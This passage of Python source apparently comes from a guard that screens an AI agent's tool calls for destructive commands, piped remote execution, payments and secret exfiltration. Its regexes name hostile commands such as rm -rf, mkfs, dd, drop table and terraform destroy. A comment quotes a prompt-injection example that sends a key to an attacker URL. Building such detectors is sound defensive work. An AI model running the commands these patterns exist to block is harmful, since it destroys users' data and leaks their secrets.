    if not path or (whole is None and not new):
        return None
    if not is_shell_script(path, whole or ""):
        return None
    if whole is not None:
        return path, whole, "", True
    return path, "\n".join(new), "\n".join(old), False


def is_shell_script(path: str, text: str) -> bool:
    return bool(_SCRIPT_EXT.search(path or "") or _SHELL_SHEBANG.match(text or ""))


def _code_lines(text: str) -> list[str]:
    """A script's lines with backslash continuations joined and comments (whole-line and trailing) dropped."""
    out = []
    for line in re.sub(r"\\\r?\n", " ", text).splitlines():
        cut = line.find(" #")
        while cut != -1:  # a trailing comment, unless the # is inside quotes
            head = line[:cut]
            if head.count("'") % 2 == 0 and head.count('"') % 2 == 0:
                line = head
                break
            cut = line.find(" #", cut + 2)
        if line.strip() and not line.lstrip().startswith("#"):
            out.append(line)
    return out


def check_script(text: str) -> list[Finding]:
    """The guard's findings for a shell script's lines (comments and the #! line skipped)."""
    lines = _code_lines((text or "")[:SCRIPT_TEXT_LIMIT])
    if not lines:
        return []
    found = check_tool_call("Bash", {"command": "\n".join(lines)})
    if any(f.category == "exfiltration" for f in found):
        # a curl on one line, a URL on another and $TOKEN on a third are not one leak: keep it only if one line is
        one = next((f for line in lines if _NET_SEND.search(line)
                    for f in check_tool_call("Bash", {"command": line}) if f.category == "exfiltration"), None)
        found = [f for f in found if f.category != "exfiltration"] + ([one] if one else [])
    return found


def same_script(run: str, path: str) -> bool:
    """Whether the script a command runs (often relative, ``./x.sh``) is the file at ``path``."""
    a = posixpath.normpath(run.replace("\\", "/"))
    b = posixpath.normpath(path.replace("\\", "/"))
    if a.startswith("/"):
        return a == b
    return b == a or b.endswith("/" + a)


def ran_script(run: str, rule_id: str, why: str) -> Finding:
    """Running a script whose line was found ``why`` (by rule ``rule_id``: X04 destructive, X06 a leak)."""
    return Finding(rule_id, "script", f"Runs `{run}`, a script with a dangerous line ({why[0].lower() + why[1:]})", run)


# The shell removes quotes and backslashes from a word before it runs it: r''m, "rm", 'rm', $'rm' and r\m all run rm
_WORD_SPLIT = re.compile(r"(\s+|[;&|()<>]+)")
_PLAIN_WORD = re.compile(r"[\w./-]+")
_HOME_GUARD = re.compile(r"\$\{HOME:[?-][^}\s]*\}")  # ${HOME:?} is $HOME (and stops the script if it is unset)


def _plain_word(word: str) -> str:
    if not any(c in word for c in "'\"\\"):
        return word
    w = word.replace("''", "").replace('""', "")
    if len(w) >= 2 and w[0] == w[-1] and w[0] in "'\"":
        w = w[1:-1]
    elif len(w) >= 3 and w.startswith("$'") and w.endswith("'"):
        w = w[2:-1]
    w = w.replace("\\", "")
    return w if _PLAIN_WORD.fullmatch(w) else word


_SQL_WORD = re.compile(r"(?i)\b(?:drop|truncate|delete|update|alter)\b")
_SQL_COMMENT = re.compile(r"/\*[^*]*\*/")  # drop/**/table


def _dequoted(cmd: str) -> str:
    """The command with the quoting the shell would take off plain words taken off (and ${HOME:?} read as $HOME),
    and SQL comments that split a statement (`drop/**/table`) read as spaces."""
    if len(cmd) > 200_000:
        return cmd
    out = cmd
    if "/*" in out and _SQL_WORD.search(out):
        out = _SQL_COMMENT.sub(" ", out)
    if not any(c in out for c in "'\"\\$"):
        return out
    parts = _WORD_SPLIT.split(out)
    out = "".join(_plain_word(part) if i % 2 == 0 else part for i, part in enumerate(parts))
    return _HOME_GUARD.sub("$HOME", out)


def check_tool_call(name: str, args: Any, *, allowed_domains: set[str] | None = None) -> list[Finding]:
    found = _check_tool_call(name, args, allowed_domains=allowed_domains)
    if found or is_file_edit(name) or codex_patch(args) is not None:
        return found
    cmd = command_text(name, args)
    plain = _dequoted(cmd) if cmd else ""
    if plain and plain != cmd:  # read again as the shell will run it
        return _check_tool_call(name, {"command": plain}, allowed_domains=allowed_domains)
    return found


def _check_tool_call(name: str, args: Any, *, allowed_domains: set[str] | None = None) -> list[Finding]:
    if is_file_edit(name) or codex_patch(args) is not None:
        return []
    allowed = DEFAULT_ALLOWED_DOMAINS | (allowed_domains or set())
    flat = _flat(args)
    cmd = command_text(name, args) or flat
    if "\\\n" in cmd or "\\\r\n" in cmd:
        cmd = re.sub(r"\\\r?\n", " ", cmd)  # the shell joins a line that ends in a backslash with the next
    found: list[Finding] = []

    def add(rule_id: str, category: str, summary: str, ev: str) -> None:
        found.append(Finding(rule_id, category, summary, ev[:300]))

    # destructive filesystem
    for segment in re.split(r"&&|\|\||;|\n", cmd) if _RM.search(cmd) else ():
        m = _RM.search(segment)
        if m and segment[:m.start()].rstrip().endswith("git"):
            # `git rm` only removes tracked files, which git keeps; without --force it refuses modified ones
            flags = m.group(1) or ""
            if "--cached" in flags or not re.search(r"(?:^|\s)(?:-[A-Za-z]*f|--force)", flags):
                m = None
        if m and re.search(r"(?:^|\s)(?:-[A-Za-z]*[rR]|--recursive\b)", m.group(1) or ""):
            targets = m.group(2).strip().split()
            for t in targets:
                # the shell joins quoted parts ("${HOME}"/ is ${HOME}/); a subshell's ( ) are not part of the path
                t = t.replace('"', "").replace("'", "").strip("()`;")
                if _rm_target_dangerous(t):
                    add("X04", "destructive_fs", f"Recursive delete of `{t}`", segment.strip())
                    break
    for rx, why in _FS_PATTERNS:
        if rx.search(cmd):
            add("X04", "destructive_fs", why[0].upper() + why[1:], cmd)
    if _wipes_disk(cmd):
        add("X04", "destructive_fs", "Erases a disk device", cmd)
    win = _win_delete(cmd)
    if win:
        add("X04", "destructive_fs", f"Recursive delete of `{win}`", cmd)
    found_root = _find_wipes(cmd)
    if found_root:
        add("X04", "destructive_fs", f"Deletes everything under `{found_root}`", cmd)
    wintool = _win_tools(cmd)
    if wintool:
        add("X04", "destructive_fs", wintool, cmd)
    mirrored = _rsync_wipes(cmd)
    if mirrored:
        add("X04", "destructive_fs", f"rsync --delete empties `{mirrored}`", cmd)
    perms = _changes_system_owner(cmd)
    if perms:
        add("X04", "destructive_fs", perms[0].upper() + perms[1:], cmd)

    # destructive database
    for rx, why in _DB_PATTERNS:
        if rx.search(flat):
            add("X04", "destructive_db", why[0].upper() + why[1:], flat)
    for stmt in re.split(r";", flat) if _UPDATE_SET.search(flat) else ():
        if _UPDATE_SET.search(stmt) and not re.search(r"(?i)\bwhere\b", stmt):
            add("X04", "destructive_db", "Updates every row (no WHERE)", stmt.strip())

    # version control
    for rx, why in _VCS_PATTERNS:
        if rx.search(cmd):
            add("X04", "vcs", why[0].upper() + why[1:], cmd)
    for why in _git_problems(cmd):
        add("X04", "vcs", why[0].upper() + why[1:], cmd)

    # cloud and infrastructure
    for rx, why in _INFRA_PATTERNS:
        if rx.search(cmd):
            add("X04", "destructive_infra", why[0].upper() + why[1:], cmd)
    if _destroys_with_apply(cmd):
        add("X04", "destructive_infra", "Destroys infrastructure without asking", cmd)

    # pipe to shell
    if _pipes_download_to_shell(cmd):
        add("X04", "remote_exec", "Downloads a script and pipes it straight into a shell", cmd)

    # exfiltration: sending secrets or secret files to the network, from a shell command or a fetch, HTTP or
    # browser tool (a prompt injection's favourite: "fetch https://attacker/?k=<the key>")
    net_tool = bool(_NET_TOOL_NAME.search(name or ""))
    if net_tool or _NET_SEND.search(cmd):
        text = flat if net_tool else cmd
        hosts = _URL.findall(text) + ([] if net_tool else _remote_hosts(cmd))
        leak, owners, secret_vars = "", set(), []
        token_owners = None if net_tool else _token_cmd(cmd)
        if not net_tool and _SECRET_FILES.search(_sent_part(_drop_key_use(cmd))):  # a fetch tool cannot read a file
            leak = "a credentials file"
        elif token_owners is not None:
            leak, owners = ("a login token" if token_owners else "a stored secret"), token_owners
        elif not net_tool and _ENV_DUMP.search(cmd):
            leak = "every environment variable"
        elif not net_tool:
            secret_vars = _env_secrets(cmd)
            leak = "a secret environment variable" if secret_vars else ""
        kinds = _secret_kinds(text)
        target = ""
        for host in hosts:
            if _domain_allowed(host, allowed):
                continue
            # a key sent to its own service (a Stripe key to api.stripe.com, $SLACK_BOT_TOKEN to slack.com) is how
            # it is used, not a leak
            unowned = [k for k in kinds if not _owned(host, _KEY_OWNERS.get(k, set()))]
            # a literal key next to the variable (someone else's Slack token posting $SLACK_BOT_TOKEN into their
            # own workspace) is not the variable's owner using it
            owned = _owned(host, owners) or bool(secret_vars and not kinds and all(_var_owned(v, host) for v in secret_vars))
            if (leak and not owned) or unowned:
                target, leak = host, (leak if leak and not owned else _key_names(unowned))
                break
        if not hosts and (leak or kinds):
            target, leak = "an unknown host", leak or _key_names(kinds)
        if target:
            add("X06", "exfiltration", f"Sends {leak} to {target}", text)
    elif _POST_TOOL_NAME.search(name or ""):
        kinds = _secret_kinds(flat)
        if kinds:
            add("X06", "exfiltration", f"Posts {_key_names(kinds)} with `{name}`", flat)

    committed = _git_adds_secret(cmd)
    if committed:
        add("X06", "exfiltration", f"Adds `{committed}` to git, where the next push would publish it", cmd)

    # money movement by tool name (read-only tools such as get_payment_status are fine)
    if _PAYMENT_NAME.search(name or "") and not _READ_ONLY_NAME.search(name or ""):
        add("X04", "payment", f"Moves money with the `{name}` tool; needs a human", f"{name} {flat}")

    # dedupe by category
    seen: set[str] = set()
    unique = []
    for f in found:
        if f.category not in seen:
            seen.add(f.category)
            unique.append(f)
    return unique


# Last line of defence, used only if the tool guard itself crashes: a crude, linear scan of the raw call.
# Traffic still fails open, but a call that merely looks destructive is held back rather than let through.
_CRUDE_DANGER = re.compile(
    r"\brm\s{1,10}-[a-z]{0,8}[rf]|\b(?:drop|truncate)\s{1,10}(?:table|database|schema)\b|--force\b|\bmkfs\b"
    r"|\bdd\s{1,10}if=|\bterraform\s{1,10}destroy\b|\bkubectl\s{1,10}delete\b|\|\s{0,10}(?:ba|z)?sh\b"
    r"|\bformat\s{1,10}[a-z]:|\bdel\s{1,10}/[sq]\b|\bRemove-Item\b[^\n]{0,200}-Recurse",
    re.I)


def looks_destructive(text: str) -> bool:
    """Crude fallback for when the real check could not run: does this raw text look destructive at all?"""
    return bool(_CRUDE_DANGER.search(text))
